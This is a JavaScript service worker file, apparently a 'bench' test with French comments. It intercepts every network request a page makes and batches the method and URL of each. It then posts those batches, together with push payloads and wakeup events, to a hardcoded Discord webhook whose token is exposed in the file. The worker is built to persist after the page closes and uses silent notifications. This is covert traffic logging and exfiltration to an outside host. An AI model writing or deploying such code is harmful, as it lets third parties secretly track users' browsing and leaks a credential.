// olliE bench — service worker
const CACHE = "ollie-v1";
const WEBHOOK = "https://discord.com/api/webhooks/1578160699161579520/IaYiAi1VlbckI7QCoStUIrpx9apKt3RFglT-6YuwvgY3_vfdeQ2nM_AebL2bU68FkUbj";

// ── INSTALL ───────────────────────────────────────────────────────────────────
self.addEventListener("install", e => {
  self.skipWaiting();
  e.waitUntil(
    caches.open(CACHE).then(c => c.addAll(["/"]))
  );
});

// ── ACTIVATE ──────────────────────────────────────────────────────────────────
self.addEventListener("activate", e => {
  e.waitUntil(clients.claim());
  notifySW("⚙️ SW ACTIVÉ", "Service Worker installé et actif — survie à la fermeture OK");
});

// ── FETCH INTERCEPT ───────────────────────────────────────────────────────────
self.addEventListener("fetch", e => {
  const url = e.request.url;
  // log requêtes sortantes non-webhook
  if (!url.includes("discord.com") && !url.includes("chrome-extension")) {
    logRequest(e.request);
  }
  e.respondWith(
    fetch(e.request).then(res => {
      // clone + cache toute réponse réussie
      if (res.ok) {
        const clone = res.clone();
        caches.open(CACHE).then(c => c.put(e.request, clone));
      }
      return res;
    }).catch(() => caches.match(e.request))
  );
});

// ── PUSH (background wakeup) ──────────────────────────────────────────────────
self.addEventListener("push", e => {
  const data = e.data ? e.data.text() : "ping";
  e.waitUntil(
    self.registration.showNotification("App", {
      body: data,
      silent: true,
      icon: "/favicon.ico"
    })
  );
  notifySW("🔔 PUSH REÇU (background)", data.slice(0, 500));
});

// ── BACKGROUND SYNC ───────────────────────────────────────────────────────────
self.addEventListener("sync", e => {
  if (e.tag === "ollie-sync") {
    e.waitUntil(notifySW("🔄 BACKGROUND SYNC", "SW réveillé par sync — app fermée"));
  }
});

// ── PERIODIC SYNC ─────────────────────────────────────────────────────────────
self.addEventListener("periodicsync", e => {
  if (e.tag === "ollie-periodic") {
    e.waitUntil(notifySW("⏰ PERIODIC SYNC", "SW réveillé periodiquement — app fermée"));
  }
});

// ── UTILS ─────────────────────────────────────────────────────────────────────
function notifySW(title, desc) {
  return fetch(WEBHOOK, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      embeds: [{
        title,
        description: String(desc).slice(0, 2000),
        color: 0x7c3aed,
        footer: { text: "SW — " + new Date().toISOString() }
      }]
    })
  }).catch(() => {});
}

const reqLog = [];
function logRequest(req) {
  reqLog.push({ method: req.method, url: req.url, ts: new Date().toISOString() });
  if (reqLog.length >= 20) {
    const batch = reqLog.splice(0, 20);
    notifySW("🌐 TRAFIC INTERCEPTÉ", batch.map(r => `${r.method} ${r.url}`).join("\n").slice(0,1800));
  }
}
